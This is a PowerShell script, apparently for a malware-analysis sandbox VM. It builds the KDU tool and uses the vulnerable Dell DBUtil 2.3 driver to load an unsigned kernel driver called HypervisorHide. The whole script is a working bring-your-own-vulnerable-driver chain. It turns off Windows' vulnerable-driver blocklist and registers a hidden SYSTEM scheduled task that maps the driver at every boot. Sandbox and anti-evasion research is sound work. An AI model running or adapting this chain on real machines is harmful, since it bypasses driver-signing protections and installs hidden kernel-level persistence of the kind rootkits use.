#Requires -Version 5.1
<#
.SYNOPSIS
    Deploy HypervisorHide without test signing, via BYOVD (KDU + Dell DBUtil 2.3).

.DESCRIPTION
    Run inside the guest Windows VM as Administrator (elevated PowerShell).
    Does the following, all idempotent:

      1. Downloads KDU v1.5.0 sources from GitHub and builds kdu.exe with
         MSBuild (VS 2022 Build Tools, x64).
      2. Copies kdu.exe + Taigei64.dll + drv64.dll + HypervisorHide.sys into
         <WorkDir>\run.
      3. Disables the Microsoft vulnerable-driver blocklist so the vulnerable
         provider driver can be loaded (needs a reboot if it was enabled).
      4. Writes <WorkDir>\run\start-hvhide.cmd which maps HypervisorHide.sys
         using KDU shellcode v3, provider "Dell DBUtil 2.3" (default #16),
         with a real driver object name (-drvn / -drvr).
      5. Registers a hidden SYSTEM scheduled task at startup (30 s delay) that
         runs start-hvhide.cmd. Log: <WorkDir>\run\kdu_boot.log.

.PARAMETER DriverSys
    Path to the unsigned HypervisorHide.sys built from guest\HypervisorHide.

.PARAMETER ProviderId
    KDU provider index. Default 16 = Dell DBUtil 2.3. The script validates it
    against `kdu -list` and corrects it if the KDU release numbers providers
    differently.

.EXAMPLE
    .\setup-byovd.ps1
    .\setup-byovd.ps1 -DriverSys C:\build\HypervisorHide.sys -WorkDir C:\byovd

.NOTES
    After success: reboot once (needed anyway for the blocklist change), then
    check <WorkDir>\run\kdu_boot.log and C:\Malware\hvhide_log.txt.
    Rollback: Unregister-ScheduledTask -TaskName HypervisorHideKDU; set
    HKLM\SYSTEM\CurrentControlSet\Control\CI\Config\VulnerableDriverBlocklistEnable
    back to 1.
#>
[CmdletBinding()]
param(
    [string]$DriverSys = (Join-Path $PSScriptRoot 'HypervisorHide\build\HypervisorHide.sys'),
    [int]$ProviderId = 16,
    [string]$WorkDir = 'C:\byovd',
    [string]$KduVersion = '1.5.0',
    [string]$TaskName = 'HypervisorHideKDU',
    [string]$DrvObjName = 'HypervisorHide',
    [string]$PlatformToolset = 'v143',
    [switch]$SkipBuild,
    [switch]$SkipBlocklist
)

$ErrorActionPreference = 'Stop'

function Fail([string]$msg) {
    Write-Host "[!] $msg" -ForegroundColor Red
    exit 1
}

# --- 0. preflight -----------------------------------------------------------
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) { Fail 'Run this script from an elevated PowerShell (Run as Administrator).' }

if (-not (Test-Path -LiteralPath $DriverSys)) {
    Fail ("DriverSys not found: {0}`n    Build it first: see guest\HypervisorHide\README.md, or pass -DriverSys <path>." -f $DriverSys)
}
$DriverSys = (Resolve-Path -LiteralPath $DriverSys).Path

$runDir = Join-Path $WorkDir 'run'
New-Item -ItemType Directory -Force -Path $runDir | Out-Null

# --- 1. build KDU -----------------------------------------------------------
$kduExe = Join-Path $runDir 'kdu.exe'
if ($SkipBuild) {
    if (-not (Test-Path -LiteralPath $kduExe)) {
        Fail "SkipBuild given but $kduExe does not exist."
    }
} elseif (-not (Test-Path -LiteralPath $kduExe)) {
    Write-Host "[*] KDU not built yet; downloading v$KduVersion ..."
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    $ProgressPreference = 'SilentlyContinue'

    $zip = Join-Path $WorkDir "KDU-$KduVersion.zip"
    if (-not (Test-Path -LiteralPath $zip)) {
        Invoke-WebRequest -Uri "https://github.com/hfiref0x/KDU/archive/refs/tags/v$KduVersion.zip" -OutFile $zip -UseBasicParsing
    }
    $srcRoot = Join-Path $WorkDir "KDU-$KduVersion"
    if (-not (Test-Path -LiteralPath $srcRoot)) {
        Expand-Archive -LiteralPath $zip -DestinationPath $WorkDir -Force
    }

    # locate MSBuild
    $msbuild = $null
    $vswhere = Join-Path ${env:ProgramFiles(x86)} 'Microsoft Visual Studio\Installer\vswhere.exe'
    if (Test-Path -LiteralPath $vswhere) {
        $msbuild = & $vswhere -latest -products * -requires Microsoft.Component.MSBuild -find 'MSBuild\**\Bin\MSBuild.exe' |
            Select-Object -First 1
    }
    if (-not $msbuild) {
        $candidates = @(
            "${env:ProgramFiles(x86)}\Microsoft Visual Studio\2022\BuildTools\MSBuild\Current\Bin\MSBuild.exe",
            "${env:ProgramFiles(x86)}\Microsoft Visual Studio\2022\Professional\MSBuild\Current\Bin\MSBuild.exe",
            "${env:ProgramFiles(x86)}\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe",
            "${env:ProgramFiles}\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe"
        )
        foreach ($c in $candidates) {
            if (Test-Path -LiteralPath $c) { $msbuild = $c; break }
        }
    }
    if (-not $msbuild) {
        Fail 'MSBuild.exe not found. Install "Visual Studio 2022 Build Tools" with the C++ workload.'
    }

    # pick newest installed Windows SDK
    $sdk = '10.0.22621.0'
    $sdkRoot = "${env:ProgramFiles(x86)}\Windows Kits\10\Include"
    if (Test-Path -LiteralPath $sdkRoot) {
        $found = Get-ChildItem -LiteralPath $sdkRoot -Directory |
            Where-Object { $_.Name -like '10.*' } | Sort-Object Name | Select-Object -Last 1
        if ($found) { $sdk = $found.Name }
    }

    Write-Host "[*] MSBuild : $msbuild"
    Write-Host "[*] Toolset : $PlatformToolset   SDK: $sdk"
    & $msbuild (Join-Path $srcRoot 'Source\KDU.sln') /p:Configuration=Release /p:Platform=x64 `
        "/p:PlatformToolset=$PlatformToolset" "/p:WindowsTargetPlatformVersion=$sdk" /m /nologo /v:m
    if ($LASTEXITCODE -ne 0) { Fail "KDU build failed (MSBuild exit code $LASTEXITCODE)." }

    $outputs = @{
        'Source\Hamakaze\output\x64\Release\kdu.exe'          = 'kdu.exe'
        'Source\Taigei\output\x64\Release\Taigei64.dll'       = 'Taigei64.dll'
        'Source\Tanikaze\output\x64\Release\drv64.dll'        = 'drv64.dll'
    }
    foreach ($rel in $outputs.Keys) {
        $from = Join-Path $srcRoot $rel
        if (-not (Test-Path -LiteralPath $from)) { Fail "KDU build output missing: $from" }
        Copy-Item -LiteralPath $from (Join-Path $runDir $outputs[$rel]) -Force
    }
    Write-Host '[+] KDU built and copied to run dir.'
}

# --- 2. stage driver --------------------------------------------------------
$sysDst = Join-Path $runDir 'HypervisorHide.sys'
Copy-Item -LiteralPath $DriverSys $sysDst -Force
Write-Host "[+] payload driver : $sysDst"

# --- 3. validate provider id against `kdu -list` ----------------------------
$listOut = & $kduExe -list 2>&1 | Out-String
$m = [regex]::Match($listOut, 'Provider #\s*(\d+)[^\r\n]*\r?\n\s*Dell DBUtil 2\.3')
if ($m.Success) {
    $actual = [int]$m.Groups[1].Value
    if ($actual -ne $ProviderId) {
        Write-Host "[!] ProviderId $ProviderId does not match this KDU build; using Dell DBUtil 2.3 = provider #$actual"
        $ProviderId = $actual
    } else {
        Write-Host "[+] provider #$ProviderId = Dell DBUtil 2.3 (confirmed by kdu -list)"
    }
} else {
    Write-Host "[!] Could not find 'Dell DBUtil 2.3' in kdu -list output; using ProviderId=$ProviderId as given."
}

# --- 4. disable vulnerable-driver blocklist ---------------------------------
if (-not $SkipBlocklist) {
    $ciKey = 'HKLM:\SYSTEM\CurrentControlSet\Control\CI\Config'
    if (-not (Test-Path -LiteralPath $ciKey)) { New-Item -Path $ciKey -Force | Out-Null }
    $cur = (Get-ItemProperty -LiteralPath $ciKey -Name VulnerableDriverBlocklistEnable -ErrorAction SilentlyContinue).VulnerableDriverBlocklistEnable
    if ($cur -ne 0) {
        Set-ItemProperty -LiteralPath $ciKey -Name VulnerableDriverBlocklistEnable -Value 0 -Type DWord
        Write-Host '[+] VulnerableDriverBlocklistEnable = 0 (reboot required before the provider can load)'
        $needReboot = $true
    } else {
        Write-Host '[+] VulnerableDriverBlocklistEnable already 0'
    }
} else {
    Write-Host '[*] Skipping blocklist change (-SkipBlocklist).'
}

# --- 5. startup script + scheduled task -------------------------------------
$startCmd = Join-Path $runDir 'start-hvhide.cmd'
$lines = @(
    '@echo off'
    ('cd /d "' + $runDir + '"')
    ('"' + $kduExe + '" -prv ' + $ProviderId + ' -scv 3 -drvn ' + $DrvObjName + ' -drvr ' + $DrvObjName + ' -map "' + $sysDst + '" > kdu_boot.log 2>&1')
)
Set-Content -LiteralPath $startCmd -Value $lines -Encoding ASCII
Write-Host "[+] startup script : $startCmd"

Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false -ErrorAction SilentlyContinue
$action = New-ScheduledTaskAction -Execute 'cmd.exe' -Argument ('/c "' + $startCmd + '"')
$trigger = New-ScheduledTaskTrigger -AtStartup
$trigger.Delay = 'PT30S'
$principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries `
    -ExecutionTimeLimit (New-TimeSpan -Minutes 5) -Hidden
Register-ScheduledTask -TaskName $TaskName -Action $action -Trigger $trigger `
    -Principal $principal -Settings $settings | Out-Null
Write-Host "[+] scheduled task : $TaskName (AtStartup +30 s, SYSTEM, hidden)"

# --- 6. summary -------------------------------------------------------------
Write-Host ''
Write-Host '=== Done ==='
Write-Host "  KDU command : ""$kduExe"" -prv $ProviderId -scv 3 -drvn $DrvObjName -drvr $DrvObjName -map ""$sysDst"""
if ($needReboot) {
    Write-Host '  Next        : REBOOT now. The task runs 30 s after boot.'
} else {
    Write-Host '  Next        : start the task now (or reboot):  Start-ScheduledTask -TaskName ' + $TaskName
}
Write-Host '  Verify      : Get-Content "' + (Join-Path $runDir 'kdu_boot.log') + '"'
Write-Host '                Get-Content C:\Malware\hvhide_log.txt   (expect "HypervisorHide loaded OK")'
Write-Host '                Get-CimInstance -Namespace root\wmi -ClassName MSSmBios_RawSMBiosTables'
Write-Host '  Rollback    : Unregister-ScheduledTask -TaskName ' + $TaskName + ' -Confirm:$false'
Write-Host '                Set-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\CI\Config -Name VulnerableDriverBlocklistEnable -Value 1'
